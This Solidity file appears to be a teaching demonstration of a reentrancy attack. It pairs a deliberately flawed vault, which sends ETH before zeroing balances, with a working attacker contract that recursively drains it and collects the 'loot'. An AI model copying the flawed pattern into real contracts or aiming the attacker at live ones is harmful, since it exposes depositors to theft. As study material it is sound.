// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

/// @title VulnerableVault
/// @notice INTENTIONALLY VULNERABLE CONTRACT - FOR EDUCATION ONLY
/// @dev This contract has security bugs to demonstrate attacks. DO NOT USE IN PRODUCTION.

/// @notice Vault vulnerable to reentrancy attack
contract VulnerableVault {
    mapping(address => uint256) public balances;

    /// @notice Deposit ETH into the vault
    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    /// @notice VULNERABLE: Sends ETH before updating balance
    /// @dev An attacker can call withdraw() recursively
    function withdraw() public {
        uint256 balance = balances[msg.sender];
        require(balance > 0, "No balance");

        // BUG: Send ETH before updating state
        (bool success, ) = msg.sender.call{value: balance}("");
        require(success, "Transfer failed");

        // This executes AFTER the call, allowing reentrancy
        balances[msg.sender] = 0;
    }

    /// @notice View total contract balance
    function getContractBalance() public view returns (uint256) {
        return address(this).balance;
    }
}

/// @notice Attacker contract to demonstrate the vulnerability
/// @dev For educational purposes only - shows how the attack works
contract Attacker {
    VulnerableVault public vault;
    uint256 public attackCount;

    constructor(address _vault) {
        vault = VulnerableVault(_vault);
    }

    /// @notice Starts the attack
    function attack() external payable {
        require(msg.value >= 1 ether, "Need 1 ETH to attack");

        // Deposit first
        vault.deposit{value: 1 ether}();

        // Start withdrawal (this triggers reentrancy)
        vault.withdraw();
    }

    /// @notice Executes when the vault sends ETH
    /// @dev This is the trick: we call withdraw() again
    receive() external payable {
        attackCount++;

        // Keep attacking while the vault has funds
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }

    /// @notice Withdraw stolen funds
    function collectLoot() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}
